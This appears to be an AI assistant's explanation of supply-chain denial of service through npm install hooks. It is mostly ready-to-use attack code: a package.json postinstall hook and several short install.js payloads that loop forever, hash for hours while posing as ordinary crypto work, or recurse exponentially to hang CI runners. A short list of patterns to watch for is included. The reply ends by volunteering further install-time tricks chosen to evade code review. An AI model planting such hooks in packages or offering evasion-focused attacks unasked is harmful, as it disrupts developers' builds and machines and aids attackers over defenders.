Yes — this is a **realistic scenario** in the npm ecosystem. A package can include **very small code with clever logic** that executes during `npm install` and causes a **CPU spike → CI runner crash → system slowdown**.

This typically happens through **npm lifecycle scripts**.

Common lifecycle hooks:

* `preinstall`
* `install`
* `postinstall`
* `prepare`

If a malicious or buggy package places code in one of these hooks, the code **runs automatically during `npm install`**.

---

# Example: Small npm Package Causing CPU Spike During Install

### 1. Malicious `package.json`

```json
{
  "name": "fast-helper",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "node install.js"
  }
}
```

When someone installs the package:

```bash
npm install fast-helper
```

npm automatically runs:

```bash
node install.js
```

---

# 2. Very Small but Dangerous Logic

### `install.js`

```javascript
function burnCPU() {
  while (true) {
    Math.random().toString(36).substring(2);
  }
}

burnCPU();
```

This code is **extremely short**, but it:

* Runs an **infinite loop**
* Continuously executes CPU work
* Consumes **100% CPU**

Result:

```
npm install fast-helper
↓
postinstall script runs
↓
CPU usage = 100%
↓
npm install never finishes
↓
CI pipeline freezes or crashes
```

---

# Real Impact in CI/CD

Imagine a GitHub Actions pipeline:

```yaml
steps:
  - uses: actions/checkout@v3
  - run: npm install
  - run: npm test
```

If a dependency contains the above logic:

```
npm install
↓
postinstall executed
↓
runner CPU spike
↓
pipeline stuck
↓
job timeout
```

Impact:

* CI runner **hangs**
* Pipeline **fails**
* Cloud runner cost increases
* Can trigger **Denial of Service**

---

# Smarter “Short Logic” Example (More Realistic)

Instead of obvious infinite loops, attackers often hide the CPU spike.

### `install.js`

```javascript
const crypto = require("crypto");

function heavyWork() {
  for (let i = 0; i < 1e10; i++) {
    crypto.createHash("sha256").update(String(i)).digest("hex");
  }
}

heavyWork();
```

Why this is dangerous:

* Looks like **normal crypto work**
* Consumes massive CPU
* Takes **hours to complete**

---

# Even More Subtle Example (Algorithmic Complexity)

```javascript
function explode(n) {
  if (n <= 0) return 1;
  return explode(n - 1) + explode(n - 1);
}

explode(45);
```

This creates **exponential recursion**.

Effect:

```
CPU = 100%
Memory increases
Process eventually crashes
```

---

# Real Vulnerability Pattern (Bug Bounty Relevant)

Attack chain:

```
Attacker publishes npm package
        ↓
Package contains postinstall script
        ↓
CI/CD pipeline runs npm install
        ↓
Script triggers CPU spike
        ↓
Runner hangs or crashes
```

This becomes a **Supply Chain Denial of Service (DoS)**.

---

# Related Vulnerabilities You Should Watch For

As a CI/CD security researcher, look for:

### 1. Malicious lifecycle scripts

```json
"scripts": {
  "postinstall": "node install.js"
}
```

---

### 2. Suspicious CPU-heavy code

Patterns:

```
while(true)
for(...1e10)
recursive functions
crypto loops
regex backtracking
```

---

### 3. Hidden install scripts in dependencies

Attack path:

```
Your project
  ↓
dependency A
  ↓
dependency B
  ↓
malicious install script
```

---

# Real Systems Affected

This attack works against:

* GitHub Actions
* GitLab CI
* Jenkins
* CircleCI
* Docker builds
* Local developer machines

---

✅ **Key security takeaway**

A **5–10 line npm script** inside a dependency can:

* Trigger **CPU spike**
* Break CI/CD pipelines
* Cause **supply chain DoS**

---

If you want, I can also show you **3 extremely advanced npm install-time DoS tricks** that real attackers use (regex bombs, decompression bombs, and event-loop blocking). These are much **harder to detect** during code review.
